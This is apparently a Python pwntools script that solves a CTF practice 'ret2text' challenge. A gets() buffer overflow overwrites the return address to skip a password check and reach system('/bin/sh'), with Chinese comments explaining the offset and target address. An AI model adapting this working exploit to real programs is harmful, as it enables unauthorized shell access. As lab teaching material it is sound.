#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 基础题 1：ret2text
#   题目：secure() 里先 srand(time(NULL))、rand() 生成密码，scanf 读入猜测，
#         只有猜对才执行 system("/bin/sh")；main() 里 gets(buf) 可以溢出。
#   思路：不猜密码，直接把返回地址改成 0x0804863a（secure+0x3d，cmp 之后、
#         system 调用之前），程序自己会把 "/bin/sh" 压栈再 call system。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'          # 关掉 pwntools 的日志，只留我们自己的说明
context.binary = elf = ELF('../ret2text/ret2text')

OFFSET = 112                          # char buf[100] 在 ebp-0x6c，+4 是 saved ebp
RET_ADDR = 0x0804863a                 # secure+0x3d：movl $"/bin/sh",(%esp); call system
SYSTEM_PLT = elf.plt['system']
BIN_SH = next(elf.search(b'/bin/sh'))

title("1/8", 'ret2text —— 代码段里已经有 system("/bin/sh")')
show_checksec(elf)
kv("关键地址", 'secure=%#x  system@plt=%#x  "/bin/sh"=%#x' % (elf.symbols['secure'], SYSTEM_PLT, BIN_SH))
kv("溢出偏移", "%d 字节（缓冲区在 ebp-0x6c，+4 覆盖 saved ebp）" % OFFSET)

step("构造 payload")
note("'A' * %d                    填满缓冲区 + saved ebp" % OFFSET)
note("p32(%#x)                返回地址 = secure+0x3d" % RET_ADDR)
note("这一行等价于替程序“答对了密码”，跳过 rand() 判断，直接 system(\"/bin/sh\")")

io = process(elf.path)
io.recvuntil(b'do you know anything?\n')

step("发送 payload，共 %d 字节" % (OFFSET + 4))
io.sendline(b'A' * OFFSET + p32(RET_ADDR))

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2text==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
